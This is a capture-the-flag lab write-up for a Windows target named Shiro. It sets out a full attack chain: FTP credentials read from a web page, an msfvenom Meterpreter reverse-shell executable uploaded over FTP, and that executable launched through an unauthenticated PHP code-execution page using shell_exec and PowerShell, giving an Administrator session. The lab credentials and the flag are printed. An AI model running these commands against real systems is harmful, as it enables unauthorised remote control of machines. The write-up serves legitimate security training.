# Shiro – Cybersecurity Lab

##  Overview

Shiro is a Windows penetration testing lab focused on network enumeration, FTP credential discovery, file upload, web directory enumeration, and unauthenticated remote code execution.

The assessment begins with identifying exposed services on the target Windows machine. The web server reveals FTP credentials in an assignment-submission notice. These credentials provide access to the FTP service, where a Windows Meterpreter reverse shell executable can be uploaded.

Further web enumeration identifies a PHP Utility Belt application under the `/dev/` directory. This application accepts and executes arbitrary PHP code without authentication. It is used to locate the uploaded executable and launch it through PowerShell.

The resulting Meterpreter session provides access as `SHIRO\Administrator`, allowing retrieval of the final flag without a separate privilege-escalation step.

##  Objectives

- Perform network and service enumeration.
- Identify exposed FTP, HTTP, and other services.
- Discover credentials disclosed by a web application.
- Authenticate to the FTP service.
- Generate and upload a Windows reverse shell payload.
- Enumerate hidden web directories.
- Identify an unauthenticated PHP code execution vulnerability.
- Locate the uploaded executable on the Windows filesystem.
- Execute the payload using PowerShell.
- Obtain an Administrator-level Meterpreter session.
- Retrieve the final flag.

##  Lab Information

| Category | Details |
|---|---|
| Machine Name | Shiro |
| Target IP | `10.0.0.218` |
| Hostname | Unfold |
| Operating System | Windows |
| Domain | N/A |
| FTP Credentials | `student:mywork` |
| FTP Server | FileZilla Server 0.9.41 beta |
| Web Server | Apache 2.4.56 |
| PHP Version | PHP 8.2.4 |
| Database Service | Microsoft SQL/MariaDB listener on port 3306 |
| Initial Access | FTP upload and web command execution |
| Final Access | `SHIRO\Administrator` |

##  Tools Used

- Kali Linux
- Nmap
- DIRB
- FTP
- msfvenom
- Netcat / Metasploit
- Metasploit Framework
- PHP Utility Belt
- PowerShell
- Windows Command Prompt

##  Methodology

### 1. Port Scanning and Service Enumeration

An initial Nmap scan is performed against the target:

nmap 10.0.0.218

<img width="2560" height="1600" alt="Screenshot 2026-11-17 175749" src="https://github.com/user-attachments/assets/dfa4e674-3081-4c99-bffd-ec1a3566d18c" />

A full version-detection scan is used to identify running services:

nmap -sV -p- 10.0.0.218

The report identifies the following services and components:

| Port | Service / Component | Details |
|---|---|---|
| 21 | FTP | FileZilla Server 0.9.41 beta |
| 80 | HTTP | Apache 2.4.56 |
| 443 | HTTPS | Web service |
| 3306 | Database | Microsoft SQL/MariaDB listener identified in report |
| 5357 | HTTP-related service | Windows service |
| Other | Windows services | RPC and NetBIOS-related services |

The scan and host-script results indicate that the target is a Windows machine with multiple potential attack surfaces.

### 2. Credential Disclosure on the Web Server

The target web server is accessed through a browser:

http://10.0.0.218/

<img width="2560" height="1600" alt="Screenshot 2026-11-17 175559" src="https://github.com/user-attachments/assets/8b61af23-7174-426b-b60a-36ae3054eb9b" />

The page displays an assignment-submission notice requesting users to log in to FTP and submit their documents.

The page exposes valid FTP credentials in plain text.

**Discovered credentials:**

| Username | Password |
|---|---|
| student | mywork |

These credentials provide the first foothold into the FTP service.

### 3. Building a Windows Reverse Shell Payload

A Windows x64 Meterpreter reverse TCP payload is generated using msfvenom.

msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=10.0.0.156 LPORT=1234 -f exe -o kir.exe

<img width="2248" height="434" alt="Screenshot 2026-11-17 180341" src="https://github.com/user-attachments/assets/2378e6b6-bfce-4554-b2e7-62f1ed93aeb2" />

**Payload details:**

| Parameter | Value |
|---|---|
| Payload | windows/x64/meterpreter/reverse_tcp |
| LHOST | `10.0.0.156` |
| LPORT | `1234` |
| Output Format | EXE |
| Output File | `kir.exe` |

The generated executable is named `kir.exe`.

### 4. Testing and Using the FTP Upload

The FTP service is accessed using the credentials discovered on the web page.

ftp 10.0.0.218

<img width="2534" height="1040" alt="Screenshot 2026-11-17 180423" src="https://github.com/user-attachments/assets/d439adeb-8c0e-44df-818d-2f0ae42bbd8d" />

Enter the credentials when prompted:

```text
Username: student
Password: mywork
```

The FTP server accepts the login and permits file uploads.

The generated executable is transferred using:

put kir.exe

The transfer completes successfully, confirming that the FTP account can upload files to the server.

At this stage, the exact filesystem location of the uploaded executable is not yet known.

### 5. Web Directory Enumeration

DIRB is used to discover hidden directories and files on the web server:

dirb http://10.0.0.218/ common.txt -w

<img width="2560" height="1600" alt="Screenshot 2026-11-17 180932" src="https://github.com/user-attachments/assets/764a89da-7b1a-4465-b536-5e82543495cc" />

The scan identifies a `/dev/` directory containing an `index.php` file.

The following URL is accessed:

http://10.0.0.218/dev/index.php

<img width="2560" height="1600" alt="Screenshot 2026-11-17 175542" src="https://github.com/user-attachments/assets/b1205007-6ecf-44d9-96d2-f8b15317c1fd" />

The page displays an application titled **PHP Utility Belt**.

### 6. Identifying Remote Code Execution

The PHP Utility Belt application provides a text area for PHP code and a Run button.

Testing reveals that the application executes submitted PHP code on the Windows host without requiring authentication.

This provides an unauthenticated remote code execution capability.

The PHP `shell_exec()` function is used to execute Windows commands through the application.

### 7. Locating the Uploaded Payload

Because the FTP and web server filesystem mapping is not initially known, a Windows file-search command is executed through PHP Utility Belt.

The report uses:

<?php
$command = "where /r C:\\ kir.exe";
$output = shell_exec($command);
echo $output;
?>

<img width="2560" height="1056" alt="Screenshot 2026-11-17 180815" src="https://github.com/user-attachments/assets/6a2b6d8c-8379-4b93-b53c-7a845c5557b0" />

The command searches the C: drive for the uploaded executable.

**Discovered payload location:**

C:\docs\kir.exe

This confirms that the FTP upload placed the executable inside the `C:\docs\` directory.

### 8. Executing the Payload Through PowerShell

A Metasploit handler is configured on the attacking machine using the same payload and callback settings used during payload generation.

The PHP Utility Belt application is then used to execute the uploaded file through PowerShell.

The report uses:

<?php
$command = "powershell -NoProfile -Command \"Start-Process -FilePath 'C:\\docs\\kir.exe'\"";
$output = shell_exec($command);
echo $output;
?>

<img width="2556" height="940" alt="Screenshot 2026-11-17 181208" src="https://github.com/user-attachments/assets/8902f307-276c-49d4-b8d0-efcfa5baea83" />

The `Start-Process` PowerShell command launches the uploaded executable.

Once the executable runs, it initiates a reverse connection to the attacking machine.

### 9. Catching the Meterpreter Session

The Metasploit `exploit/multi/handler` module is configured with the Windows x64 reverse TCP payload.

Handler configuration:

use exploit/multi/handler
set payload windows/x64/meterpreter/reverse_tcp
set LHOST 10.0.0.156
set LPORT 1234
run

<img width="2226" height="590" alt="Screenshot 2026-11-17 181221" src="https://github.com/user-attachments/assets/6a3b2b7d-7d1b-4dca-a39c-9f0b55d4a311" />

When `kir.exe` executes on the target, the handler receives the reverse connection.

A Meterpreter session opens successfully.

### 10. Verifying Administrator Access

The current identity is checked using:

getuid

<img width="896" height="282" alt="Screenshot 2026-11-17 181315" src="https://github.com/user-attachments/assets/6600bc81-335c-40b5-af12-044ac7081405" />

The output confirms:

Server username: SHIRO\Administrator

A Windows command shell is opened:

shell

The system reports:

Microsoft Windows [Version 10.0.17763.1]

This confirms that the reverse shell is running with Administrator privileges.

**Important:** No separate Windows privilege-escalation technique was required in this lab. The payload executed under the Administrator identity, as documented in the report.

### 11. Post-Exploitation and Flag Retrieval

The Administrator's desktop directory is accessed:

cd C:\Users\Administrator\Desktop

The directory contents are listed:

dir

A file named `flag.txt` is identified.

The flag is displayed using:

type flag.txt

<img width="1230" height="1150" alt="Screenshot 2026-11-17 181429" src="https://github.com/user-attachments/assets/7210f51b-94c6-4606-b840-143996552d8f" />

**Final Flag:**

03190f1993566f487d48a7fad56518b8

##  Key Findings

| Finding | Description |
|---|---|
| Credential Disclosure | FTP credentials were exposed in plain text on the web page. |
| FTP File Upload | The FTP account permitted uploading an executable to the target. |
| Directory Discovery | DIRB identified the `/dev/` directory and its PHP application. |
| Unauthenticated Code Execution | PHP Utility Belt executed submitted PHP code without authentication. |
| File Location Discovery | Windows commands identified the uploaded executable at `C:\docs\kir.exe`. |
| Payload Execution | PowerShell launched the uploaded reverse shell executable. |
| Administrator Access | The resulting Meterpreter session ran as `SHIRO\Administrator`. |

##  Skills Learned

- Nmap port and service enumeration.
- Windows service identification.
- Web application enumeration.
- Credential disclosure analysis.
- FTP authentication and file transfer.
- Windows payload generation using msfvenom.
- DIRB directory enumeration.
- PHP command execution.
- Windows filesystem enumeration.
- PowerShell process execution.
- Metasploit handler configuration.
- Meterpreter session management.
- Windows Administrator access verification.
- Post-exploitation and flag retrieval.
